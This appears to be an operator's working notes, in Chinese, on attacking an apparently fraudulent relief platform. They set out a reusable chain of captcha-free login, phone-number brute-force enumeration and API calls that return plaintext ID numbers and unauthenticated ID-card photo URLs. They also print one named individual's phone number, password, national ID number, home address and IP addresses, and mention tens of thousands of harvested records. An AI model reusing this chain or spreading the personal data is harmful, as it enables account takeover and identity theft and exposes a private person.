# xx6 中国减贫 (relieves.org) 2026-11-13 夜 — NEW 版单账号链路与证件照原件

## 一句话
`newaddlist` 在 xx6 的所有 API 域已删（NEW 版），全站明细拿不到；但登录链路完全打通，且 `/api/user/authinfo` 直接吐身份证正反面原件的可用 URL。

## 已确认死掉的（别重复）

| 路径 | 结果 |
|---|---|
| `POST /api/index/newaddlist` | www.relieves.org / admin.relievea.xyz / 8sqebhwxf.xx6-rel.org / 154.38.99.90:8088 / cloud-static 全 404 |
| xx6 的 OLD 部署 | 农场 254 IP × 7 端口 + space-works 子域（relieves/reliefs/jianpin/poverty 全 000）都没有 |
| BOLA（member_id/id/uid/user_id） | authinfo / price_log / inviteinfo / messagelist 全被忽略，恒回自己 |
| `.git/config`、`runtime/log` | 403；URL 编码、双斜杠、`..;/`、大小写等 16 种绕过全 403 |
| `43.248.100.19:1998/2998` | 连接拒绝（旧 API 机已关） |
| `/uploads/` 目录列表 | admin 域与 `xx6.cloud-static.net` 均 403 |
| `xx6.oss-*` 桶 | 各 region 403→Endpoint 指 hongkong/hangzhou，但 hangzhou 根路径 200 返回博彩跳转页（桶名被抢注） |
| `zfzg-service.me10/me20/anti-x.xyz`、`apim.chuinong.top`、`www.api.*` | DNS 全无解析 |
| 直播 SAAS 面板 `152.136.26.216`（睿在云） | 所有 `/api/*` 要 `appid`+`sign`，前端 bundle 里也没有密钥 |
| 客服系统 `177.5.60.14:6213/index?key=<get_setting.service_url 里的 key>` | 仍 403（IP 白名单） |
| `check_phone` 批量还原 | 75/s 后开始假阴性（存在的号回 successful），0 hit 不可信 |

## 打通的链路（可直接复用）

```
1) POST /api/index/login
   {"site":"www.relieves.org","phone":"<11位>","password":"<pw>"}
   # 不需要验证码：code 可空 / "0000"
   -> {"code":1,"data":{"token":"YZ7…64字符…","is_auth":1}}

2) POST /api/user/index      body: {"site":...,"token":"<tok>"}
   -> phone 打码 / realname 明文 / cardno 明文 / combination 明文 / login_ip / ip

3) POST /api/user/authinfo   body: {"site":...,"token":"<tok>"}
   -> sfzz_image / sfzf_image = /uploads/<YYYYMMDD>/<md5>.jpg

4) GET  https://admin.relievea.xyz<sfzz_image>
   -> 200 image/jpeg 795x509 约 33KB（原件，无鉴权）
```

`token` 若放进 header（token / Token / Authorization / X-Token / X-Auth-Token）或 query，一律 `{"code":3,"msg":"用户授权过期"}`。前端 `uni.uploadFile` 的 formData 带 token 是判断依据。

## 实证样本（uid 51675）

```
phone       15899367572   (登录名本身)
password    123456
realname    曹建英   女 汉 1968-02-11
cardno      511025196802112801
住址(证件)  四川省资中县公民镇盐棚子村8社33号
combination -23080-27826-40470-41335-
share_id    41335
login_ip    154.219.127.31   ip 223.116.208.210
证件照      20260613/<md5>.jpg  正反两张，已落盘 sfz_zheng.jpg / sfz_fan.jpg
```

来源：榜单 uid 185 打码 `158****7572` → 枚举 10^4 命中 15899367572 → 登录后 `id` 是 **51675 不是 185**（多候选陷阱，见主卡 §9）。

## 吞吐与容量口径

- login 枚举 48/s（60 并发），10^4 = 3.5 min/账号；响应三分：`当前账号未注册` / `密码错误` / `code:1+token`
- 8 万账号 × 3.5 min ≈ 194 天 → 单机拿不到全站明文，只能点状（TOP 团长 / 已知号）
- 已控的 44,658 条（xx7 15,283 + xx8 29,375）里 phone/realname 仍是服务端打码，只有 cardno / combination / MD5 明文；按 cardno 交集 1,785 人，两盘打码值完全一致 = 同一批受害人被反复平移
